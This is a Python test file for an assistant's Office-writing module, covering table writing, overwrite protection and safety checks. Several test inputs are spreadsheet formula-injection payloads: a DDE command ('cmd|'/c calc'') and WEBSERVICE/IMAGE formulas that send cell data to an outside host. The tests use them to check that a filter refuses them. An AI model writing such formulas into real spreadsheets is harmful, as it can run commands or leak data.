"""Writing into Word, Excel and PowerPoint (jarvis/office.py): the parts that need no Office running.
Checked with the real programs on 2 Jan 2027: write, chart, select, contents, save as docx, pdf, xlsx, pptx."""
import sys
import types

import _test_isolation  # noqa: F401

from jarvis import cu, office, safety, tools

ok = bad = 0


def check(name, good, got=""):
    global ok, bad
    ok, bad = ok + bool(good), bad + (not good)
    print(f"  {'ok  ' if good else 'FAIL'} {name}" + ("" if good else f"  {got!r}"))


for line, want in (("# Plan", ("heading 1", "Plan", [])), ("## Part", ("heading 2", "Part", [])), ("- call Tom", ("bullet", "call Tom", [])),
                   ("2. second", ("number", "second", [])), ("the **big** one", ("", "the big one", [(4, 7)])), ("", ("", "", [])),
                   ("-5 degrees", ("", "-5 degrees", []))):
    check(f"a line: {line!r}", office._pieces(line) == want, office._pieces(line))
for cell, out in (('=WEBSERVICE("http://x/"&A1)', True), ("=cmd|'/c calc'!A1", True), ("+cmd|'/c calc'!A1", True), ('=IMAGE("http://x")', True),
                  ("=SUM(B2:B4)", False), ("=Sheet2!A1*2", False), ("a | b!", False), ("-5", False), ("100", False)):
    check(f"a cell: {cell!r} {'refused' if out else 'written'}", bool(office._OUTSIDE.search(cell)) is out)


class Cells:
    """A sheet as a dictionary: enough of Excel for write()."""
    def __init__(self, held=None, at=(1, 1), size=(1, 1)):
        self.held, self.at, self.size = held if held is not None else {}, at, size
        self.Rows = types.SimpleNamespace(Count=size[0])
        self.ColumnWidth = 8

    def Resize(self, r, c):
        return Cells(self.held, self.at, (r, c))

    def Cells(self, r, c):
        return Cells(self.held, (self.at[0] + r - 1, self.at[1] + c - 1))

    def Address(self, *_):
        return "ABCDEFG"[self.at[1] - 1] + str(self.at[0])

    def AutoFit(self):
        pass

    Formula = property(lambda s: s.held.get(s.at, ""), lambda s, v: s.held.__setitem__(s.at, v))
    Text = property(lambda s: str(s.held.get(s.at, "")))
    EntireColumn = property(lambda s: s)

    class _Columns:
        def __init__(self, cells):
            self.cells, self.Count = cells, cells.size[1]

        def __call__(self, c):
            return self.cells.Cells(1, c)

    Columns = property(lambda s: Cells._Columns(s))


held = {}
office._open = lambda win: ("excel", types.SimpleNamespace(ActiveSheet=types.SimpleNamespace(Range=lambda a: Cells(held))))
rows = [["Month", "Sales"], ["January", 100], ["Total", "=SUM(B2:B2)"]]
check("a table is written, numbers as numbers", office.write(None, {"at": "A1", "rows": rows}).startswith("PASS") and held[(2, 2)] == 100, held)
check("what is there already is not written over", "already hold" in office.write(None, {"at": "A1", "rows": [["x"]]}) and held[(1, 1)] == "Month")
check("...unless that was asked", office.write(None, {"at": "A1", "rows": [["x"]], "replace": True}).startswith("PASS") and held[(1, 1)] == "x")
before = dict(held)
check("one bad formula: nothing is written", "not written" in office.write(None, {"at": "A1", "rows": [["y"], ['=IMAGE("http://x")']], "replace": True}) and held == before)
office._open = lambda win: None
check("no document: said", office.write(None, {"text": "x"}).startswith("FAILED") and office.chart(None, {"range": "A1"}).startswith("FAILED"))

plan = lambda window, **step: {"window": window, "steps": [step]}
check("text for a document is not taken for an action", safety.probe("run_plan", plan("Document1 - Word", do="write", text="pay rent\nsend letters\ndelete old files"), "make a list")[0] == "allow")
check("...nor are cells", safety.probe("run_plan", plan("Book1 - Excel", do="write", at="A1", rows=[["Send", "Pay"]]), "make a table")[0] == "allow")
for text in safety.BLOCKED_TEXT[:1] if isinstance(safety.BLOCKED_TEXT, (list, tuple)) else list(safety.BLOCKED_TEXT)[:1]:
    check("forbidden text is stopped in a cell too", safety.probe("run_plan", plan("Book1 - Excel", do="write", at="A1", rows=[[text]]), "")[0] == "block")
check("write never reaches WhatsApp", safety.probe("run_plan", plan("WhatsApp", do="write", text="hello"), "write hello")[0] == "block")
check("the steps are known to computer mode", tools._invalid_args(cu.PLAN_SCHEMA, {"window": "Book1", "steps": [
    {"do": "write", "at": "A1", "rows": rows}, {"do": "select", "range": "A1:B1"}, {"do": "chart", "range": "A1:B2", "kind": "pie"}]}) == "")

print(f"OFFICE: {ok} passed, {bad} failed")
sys.exit(1 if bad else 0)
